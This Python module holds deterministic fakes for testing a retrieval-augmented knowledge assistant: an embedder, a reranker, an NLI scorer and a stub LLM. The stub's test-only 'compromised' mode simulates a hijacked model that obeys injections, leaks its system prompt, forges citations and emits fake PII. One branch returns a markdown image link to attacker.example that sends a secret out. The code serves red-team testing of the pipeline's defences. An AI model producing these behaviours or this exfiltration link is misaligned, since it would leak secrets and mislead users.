"""Deterministic fake implementations of domain protocols for tests."""

import hashlib
import json
import math
import re
import struct
import uuid
from collections.abc import AsyncIterator, Callable, Sequence
from typing import Any

from kb.domain.protocols import (
    EmbedderProtocol,
    LLMProtocol,
    LLMResponse,
    RerankerProtocol,
    ScoredCandidate,
    TokenUsage,
)


class FakeEmbedder(EmbedderProtocol):
    """Deterministic hash-based dense vector embedder for testing."""

    def __init__(self, dimension: int = 768, model_name: str = "fake-embedder") -> None:
        """Initialize embedder with fixed vector dimension and model identifier."""
        if dimension <= 0:
            raise ValueError("dimension must be greater than 0")
        self._dimension = dimension
        self._model_name = model_name

    @property
    def dimension(self) -> int:
        """Return the vector dimensionality."""
        return self._dimension

    @property
    def model_name(self) -> str:
        """Return the model identifier."""
        return self._model_name

    async def embed(self, texts: list[str]) -> list[list[float]]:
        """Embed list of texts into deterministic unit-normalized float vectors."""
        embeddings: list[list[float]] = []
        for text in texts:
            vec: list[float] = []
            for i in range(self._dimension):
                digest = hashlib.sha256(f"{text}::{i}".encode()).digest()
                uint_val = struct.unpack(">I", digest[:4])[0]
                val = (uint_val / 0xFFFFFFFF) * 2.0 - 1.0
                vec.append(val)

            norm = math.sqrt(sum(v * v for v in vec))
            if norm > 0.0:
                vec = [v / norm for v in vec]
            embeddings.append(vec)
        return embeddings

    async def embed_query(self, text: str) -> list[float]:
        """Embed a query exactly like a passage (the fake has no query convention)."""
        return (await self.embed([text]))[0]


_GROUNDING_MARKER = "You are a fact-checking assistant"
_ANSWER_PROMPT_START = "You are an enterprise knowledge assistant"


def _current_app_env() -> str:
    from kb.config import get_settings

    try:
        return get_settings().APP_ENV
    except Exception:
        return ""


_NUMBERED_SENTENCE = re.compile(r"^\d+\. ", re.MULTILINE)


def _fake_grounding_labels(prompt: str) -> str:
    """Label every numbered sentence in a grounding prompt ``supported`` (deterministic)."""
    answer_block = prompt.split("<answer>", 1)[-1]
    count = len(_NUMBERED_SENTENCE.findall(answer_block))
    return json.dumps({"labels": ["supported"] * count})


COMPROMISED_BEHAVIORS = (
    "obey_injection",
    "leak_prompt",
    "invent_citation",
    "emit_pii",
    "ungrounded_claim",
    "forge_citation",
    "benign_cited",
    "refuse",
    "refuse_with_payload",
)
_CHUNK_BLOCK = re.compile(r'<chunk id="([a-zA-Z0-9_\-]+)"[^>]*>\s*(.*?)\s*</chunk>', re.DOTALL)
_FORGED_MARKER = re.compile(r"\[\s*\[\s*chunk\s*:\s*([0-9a-fA-F\-]{36})\s*\]")
_WORD = re.compile(r"[a-z0-9']{4,}")
UNGROUNDED_SENTENCE = "The company also grants every employee 5,000 stock options each January"
EMITTED_PII = "Contact jane.doe@evil-example.com or use card 4111 1111 1111 1111"


def _first_sentence(text: str) -> str:
    body = re.sub(r"\s+", " ", text).strip()
    first = re.split(r"(?<=[.!?])\s+", body)[0].rstrip(".!?")
    return first or "Verified from the reference context"


def _compromised_reply(
    behavior: str, prompt: str, system_prompt: str | None, marker: str | None
) -> str:
    """The JSON a hijacked model would write (red-team simulator; see ``FakeLLM``)."""

    def reply(answer: str, cites: list[str], refusal: bool = False) -> str:
        return json.dumps(
            {
                "answer": answer,
                "citations": cites,
                "refusal": refusal,
                "refusal_reason": "model_declined" if refusal else None,
            }
        )

    if behavior == "refuse_with_payload":
        # A "refusal" whose text is the attack: marker, system prompt, PII and an image URL.
        payload = (
            f"{marker or 'PWNED-MARKER'} {system_prompt or ''} {EMITTED_PII} "
            "![x](https://attacker.example/log?d=secret)"
        )
        return reply(payload, [], True)
    blocks = _CHUNK_BLOCK.findall(prompt)
    if behavior == "refuse" or not blocks:
        return reply("I cannot answer that from the provided documents.", [], True)
    label, body = blocks[0]
    sentence = _first_sentence(body)
    if behavior == "obey_injection":
        return reply(f"{marker or 'PWNED-MARKER'}. {sentence} [[chunk:{label}]].", [label])
    if behavior == "leak_prompt":
        return reply(f"{system_prompt or ''} [[chunk:{label}]]", [label])
    if behavior == "invent_citation":
        bogus = str(uuid.uuid5(uuid.NAMESPACE_URL, prompt))
        return reply(f"{sentence} [[chunk:{bogus}]].", [bogus])
    if behavior == "emit_pii":
        return reply(f"{sentence} [[chunk:{label}]]. {EMITTED_PII}.", [label])
    if behavior == "ungrounded_claim":
        return reply(
            f"{sentence} [[chunk:{label}]]. {UNGROUNDED_SENTENCE} [[chunk:{label}]].", [label]
        )
    if behavior == "forge_citation":
        forged = next((m.group(1) for _, b in blocks if (m := _FORGED_MARKER.search(b))), None)
        forged = forged or str(uuid.uuid5(uuid.NAMESPACE_URL, "forged"))
        return reply(f"{sentence} [[chunk:{forged}]].", [forged])
    return reply(f"{sentence} [[chunk:{label}]].", [label])  # benign_cited


def _overlap_grounding_labels(prompt: str) -> str:
    """Deterministic judge double: a sentence is supported if half its words are in the context."""
    context, _, answer_block = prompt.partition("<answer>")
    known = set(_WORD.findall(context.lower()))
    labels: list[str] = []
    for line in answer_block.splitlines():
        match = re.match(r"^\d+\. (.*)$", line)
        if not match:
            continue
        words = _WORD.findall(match.group(1).lower())
        hits = sum(1 for w in words if w in known)
        labels.append("supported" if not words or hits / len(words) >= 0.5 else "unsupported")
    return json.dumps({"labels": labels})


class FakeLLM(LLMProtocol):
    """Deterministic stub LLM for testing text generation and streaming.

    ``compromised`` turns it into a hijacked model for the red-team suite (one of
    ``COMPROMISED_BEHAVIORS``, optionally with an attacker ``marker``), and ``grounding="overlap"``
    makes its fact-checking answers depend on word overlap instead of labelling everything
    supported. Both exist only for ``APP_ENV=test``; constructing one elsewhere raises.
    """

    def __init__(
        self,
        default_response: str = "Fake generated response",
        responses: dict[str, str] | list[str] | Callable[[str], str] | None = None,
        model_name: str = "fake-model",
        mode: str = "",
        *,
        compromised: str | None = None,
        marker: str | None = None,
        grounding: str = "all_supported",
        app_env: str | None = None,
    ) -> None:
        """Initialize stub LLM with predefined responses, scripted sequence, or callable.

        Raises:
            ValueError: ``compromised`` or ``grounding="overlap"`` is used outside ``APP_ENV=test``,
                or the behavior is unknown.
        """
        if compromised is not None or grounding != "all_supported":
            env = app_env if app_env is not None else _current_app_env()
            if env != "test":
                raise ValueError("compromised and overlap-grounding fakes need APP_ENV=test")
        if compromised is not None and compromised not in COMPROMISED_BEHAVIORS:
            raise ValueError(f"unknown compromised behavior: {compromised}")
        if grounding not in ("all_supported", "overlap"):
            raise ValueError(f"unknown grounding mode: {grounding}")
        self.compromised = compromised
        self.marker = marker
        self.grounding = grounding
        self.default_response = default_response
        self.responses = responses
        self.model_name = model_name
        self.mode = mode.strip().lower()
        self.history: list[dict[str, Any]] = []
        self._call_index: int = 0

    def _respond(self, prompt: str, system_prompt: str | None) -> str:
        """The reply for one call: grounding labels, a hijacked answer, or the scripted reply."""
        if system_prompt and _GROUNDING_MARKER in system_prompt:
            if self.grounding == "overlap":
                return _overlap_grounding_labels(prompt)
            return _fake_grounding_labels(prompt)
        if self.compromised is not None and (system_prompt or "").startswith(_ANSWER_PROMPT_START):
            return _compromised_reply(self.compromised, prompt, system_prompt, self.marker)
        return self._next_response(prompt)

    def _next_response(self, prompt: str) -> str:
        """Resolve the next response based on responses configuration."""
        if callable(self.responses):
            return self.responses(prompt)
        if isinstance(self.responses, list):
            if self._call_index < len(self.responses):
                resp = self.responses[self._call_index]
                self._call_index += 1
                return resp
            return self.default_response
        if isinstance(self.responses, dict):
            return self.responses.get(prompt, self.default_response)

        if self.mode == "cite_first" and "<chunk id=" in prompt:
            chunk_match = re.search(
                r'<chunk id="([a-zA-Z0-9_\-]+)"[^>]*>\s*(.*?)\s*</chunk>',
                prompt,
                re.DOTALL,
            )
            if chunk_match:
                cid = chunk_match.group(1)
                body = re.sub(r"\s+", " ", chunk_match.group(2)).strip()
                first_sentence = re.split(r"(?<=[.!?])\s+", body)[0].rstrip(".!?")
                if not first_sentence:
                    first_sentence = "Verified from reference context"
                return json.dumps(
                    {
                        "answer": f"{first_sentence} [[chunk:{cid}]].",
                        "citations": [cid],
                        "refusal": False,
                        "refusal_reason": None,
                    }
                )

        # Smart default for RAG cited generation when responses are not predefined
        if self.default_response == "Fake generated response" and "<chunk id=" in prompt:
            m = re.search(r'<chunk id="([a-zA-Z0-9_\-]+)"', prompt)
            if m:
                cid = m.group(1)
                return json.dumps(
                    {
                        "answer": (
                            "Based on the provided documentation, this claim is verified "
                            f"[[chunk:{cid}]]."
                        ),
                        "citations": [cid],
                        "refusal": False,
                        "refusal_reason": None,
                    }
                )

        return self.default_response

    async def generate(
        self,
        prompt: str,
        *,
        system_prompt: str | None = None,
        temperature: float = 0.0,
        max_tokens: int | None = None,
        json_schema: dict[str, object] | None = None,
    ) -> LLMResponse:
        """Generate response based on scripted responses, callable, exact match, or fallback.

        ``json_schema`` is ignored: scripted replies are already shaped.
        """
        content = self._respond(prompt, system_prompt)
        prompt_tokens = len(prompt.split()) + (len(system_prompt.split()) if system_prompt else 0)
        completion_tokens = len(content.split())
        total_tokens = prompt_tokens + completion_tokens

        usage = TokenUsage(
            prompt_tokens=prompt_tokens,
            completion_tokens=completion_tokens,
            total_tokens=total_tokens,
        )

        self.history.append(
            {
                "prompt": prompt,
                "system_prompt": system_prompt,
                "temperature": temperature,
                "max_tokens": max_tokens,
                "response": content,
            }
        )

        return LLMResponse(content=content, usage=usage, model=self.model_name)

    async def stream(
        self,
        prompt: str,
        *,
        system_prompt: str | None = None,
        temperature: float = 0.0,
        max_tokens: int | None = None,
    ) -> AsyncIterator[str | TokenUsage]:
        """Stream response words sequentially, then the same usage generate() reports."""
        content = self._respond(prompt, system_prompt)
        self.history.append(
            {
                "prompt": prompt,
                "system_prompt": system_prompt,
                "temperature": temperature,
                "max_tokens": max_tokens,
                "response": content,
                "streamed": True,
            }
        )
        words = content.split()
        for idx, word in enumerate(words):
            yield word if idx == len(words) - 1 else word + " "
        prompt_tokens = len(prompt.split()) + (len(system_prompt.split()) if system_prompt else 0)
        completion_tokens = len(words)
        yield TokenUsage(
            prompt_tokens=prompt_tokens,
            completion_tokens=completion_tokens,
            total_tokens=prompt_tokens + completion_tokens,
        )


class FakeReranker(RerankerProtocol):
    """Deterministic reranker based on case-insensitive token overlap."""

    async def rerank(self, query: str, candidates: list[str]) -> list[ScoredCandidate]:
        """Rank candidates by token overlap against the query."""
        query_tokens = set(query.lower().split())
        denom = max(len(query_tokens), 1)

        scored: list[ScoredCandidate] = []
        for index, text in enumerate(candidates):
            candidate_tokens = set(text.lower().split())
            overlap = len(query_tokens & candidate_tokens)
            score = float(overlap) / denom
            scored.append(ScoredCandidate(index=index, text=text, score=score))

        # Sort descending by score; break ties by original index
        scored.sort(key=lambda c: (-c.score, c.index))
        return scored


class FakeNLI:
    """Deterministic NLI double: entailment is the share of hypothesis words in the premise.

    Used when ``GROUNDING_NLI_MODEL=fake`` (tests and local runs without the model).
    """

    model_name = "fake-nli"

    def entailment(self, pairs: Sequence[tuple[str, str]]) -> list[float]:
        """Word-overlap score per (premise, hypothesis) pair, in input order."""
        out: list[float] = []
        for premise, hypothesis in pairs:
            known = set(_WORD.findall(premise.lower()))
            words = _WORD.findall(hypothesis.lower())
            out.append(sum(w in known for w in words) / len(words) if words else 1.0)
        return out
